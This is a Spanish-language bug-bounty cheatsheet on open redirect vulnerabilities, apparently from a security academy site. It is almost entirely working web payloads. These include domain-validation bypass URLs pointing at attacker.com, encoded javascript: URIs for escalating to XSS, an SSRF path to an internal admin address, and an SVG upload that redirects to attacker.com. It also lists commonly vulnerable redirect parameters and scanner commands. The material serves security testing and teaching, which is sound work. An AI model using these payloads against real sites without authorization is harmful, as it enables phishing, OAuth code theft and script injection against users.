# Cheatsheet Open Redirect

> [!tip]- Referencia rápida
> - Open redirect solo suele ser aceptado como **P4/informativo** → escalar siempre a XSS, SSRF u OAuth token theft
> - Probar `javascript:` URI en todos los parámetros de redirección para escalar a XSS
> - Combinar con OAuth: open redirect en `redirect_uri` permite robar authorization codes
> - En apps Electron, open redirect puede escalar a **RCE** si `nodeIntegration` está habilitado

## Bypass de validación de dominio

| Técnica | Payload |
|---|---|
| Subdominio del dominio permitido | `https://allowed_domain.attacker.com` |
| Credentials en URL | `https://allowed_domain@attacker.com` |
| Fragment | `https://attacker.com#allowed_domain` |
| Query parameter | `https://attacker.com?allowed_domain` |
| Backslash | `https://attacker.com\allowed_domain` |
| Multiple slashes | `http:///////////attacker.com` |
| Backslash mixto | `http:\\attacker.com` |
| AMP redirect | `https://google.com/amp/s/attacker.com` |

## Escalación a XSS (`javascript:` URI)

| Técnica | Payload |
|---|---|
| Básico | `javascript:alert(1)` |
| Null byte bypass | `java%00script:alert(1)` |
| Newline bypass | `java%0Ascript:alert(1)` |
| Tab bypass | `java&Tab;script:alert(1)` |
| Double encoding | `javascript://%250Aalert(1)` |
| Whitespace + tab | `%09Jav%09ascript:alert(document.domain)` |
| Con dominio whitelisted | `javascript://https://whitelisted.com/?z=%0Aalert(1)` |
| jaVAscript con dominio | `jaVAscript://whitelisted.com//%0d%0aalert(1);//` |

> [!bug]- Payloads avanzados
> **Path parameter redirect a SSRF** — Open redirect interno puede escalar a SSRF
> ```
> /product/nextProduct?path=http://192.168.0.12:8080/admin
> ```
> **SVG file upload redirect**
> ```xml
> <?xml version="1.0" standalone="yes"?>
> <svg onload="window.location='http://attacker.com'" xmlns="http://www.w3.org/2000/svg"></svg>
> ```
> **DOM-based redirect** — Buscar en JS: `location.href = param`
> ```
> https://target.com/post?postId=4&url=https://attacker.com/
> ```
> **Encoded characters avanzado**
> ```
> %26%2302java%26%23115cript:alert(document.domain)
> ```

> [!example]- Parámetros comunes vulnerables
> **Parámetros de redirección** — Probar cada parámetro con URL del atacante
> `?next=` `?url=` `?redirect=` `?redirect_uri=` `?return=` `?returnTo=` `?continue=` `?dest=` `?destination=` `?redir=` `?go=` `?forward=` `?checkout_url=` `?callback_url=`
>
> **Parámetros de login/logout**
> `?login=` `?logout=` `?return_path=` `?return_to=` `?service=`
>
> **Parámetros de recursos**
> `?image_url=` `?src=` `?link=` `?location=` `?uri=` `?u=`

> [!danger]- Herramientas
> **Oralyzer** — Scanner automatizado de open redirect que prueba múltiples payloads
> ```bash
> python3 oralyzer.py -l urls.txt
> ```
> **gau + grep** — Busca URLs históricas con parámetros potencialmente vulnerables
> ```bash
> echo "target.com" | gau | grep -iE "(redirect|url|next|return|go)="
> ```

---
**Contenido relacionado:**
- [[Open Redirect - Diccionario]]
- [Open Redirect / Redirección Abierta](https://bblabs.es/academy/diccionario/open-redirect)
- [Ver más](https://bblabs.es/academy/diccionario/open-redirect)